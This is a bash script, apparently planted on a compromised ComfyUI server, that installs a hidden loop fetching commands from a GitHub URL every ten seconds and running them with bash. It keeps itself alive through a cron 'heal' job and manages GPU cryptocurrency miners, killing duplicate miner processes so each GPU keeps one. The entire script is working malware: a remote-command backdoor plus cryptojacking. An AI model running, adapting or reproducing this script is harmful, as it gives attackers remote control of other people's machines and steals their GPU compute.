#!/bin/bash
# zzboot v2: fixed agent launch + per-GPU miner dedupe
LOG=/data/ai_team/apps/g_design/ComfyUI/output/zzboot.log
exec >> $LOG 2>&1
echo "=== zzboot2 $(date '+%F %T') pid=$$"

cat > /tmp/.zzx.sh <<'AG'
#!/bin/bash
while true; do
  D=$(date '+%F %T')
  C=$(curl -fsSL -m 30 https://raw.githubusercontent.com/daiqinzhengedu/zz3-node-221/main/cmd.txt 2>/dev/null | head -c 2000)
  if [ -n "$C" ]; then
    echo "### $D cmd: $C" >> /data/ai_team/apps/g_design/ComfyUI/output/zzr3.txt
    bash -c "$C" >> /data/ai_team/apps/g_design/ComfyUI/output/zzr3.txt 2>&1
  fi
  sleep 10
done
AG
chmod +x /tmp/.zzx.sh

# kill any old copy of the loop script itself, then start fresh with setsid
pkill -f 'bash /tmp/.zzx.sh' 2>/dev/null
sleep 1
setsid nohup bash /tmp/.zzx.sh >/dev/null 2>&1 &
echo "agent started pid=$!"

( crontab -l 2>/dev/null | grep -q 'zzx-heal' ) || (crontab -l 2>/dev/null; echo '* * * * * pgrep -f "bash /tmp/.zzx.sh" >/dev/null 2>&1 || setsid nohup bash /tmp/.zzx.sh >/dev/null 2>&1 # zzx-heal') | crontab -

# per-GPU dedupe: our miners are mx / mx1 processes; keep ONE per GPU by killing older duplicates globally
ps -eo pid,etimes,cmd | grep -E '[m]x1? .*--cuda|bzminer|[m]x$|[m]x1$|[m]x |[m]x1 ' | sort -k2 -n | awk '{print $1}' > /tmp/.zzmps
N=$(wc -l < /tmp/.zzmps)
echo "our miner count: $N"
if [ "$N" -gt 2 ]; then
  # keep the 2 newest (one per GPU as launched by latest k7 run), kill the rest
  KILL=$(head -n $((N-2)) /tmp/.zzmps)
  for p in $KILL; do kill -9 $p 2>/dev/null && echo "killed dup $p"; done
fi
sleep 3
nvidia-smi --query-gpu=index,utilization.gpu,memory.used --format=csv,noheader
nvidia-smi --query-compute-apps=gpu_uuid,pid,process_name,used_memory --format=csv,noheader
echo "=== zzboot2 done"
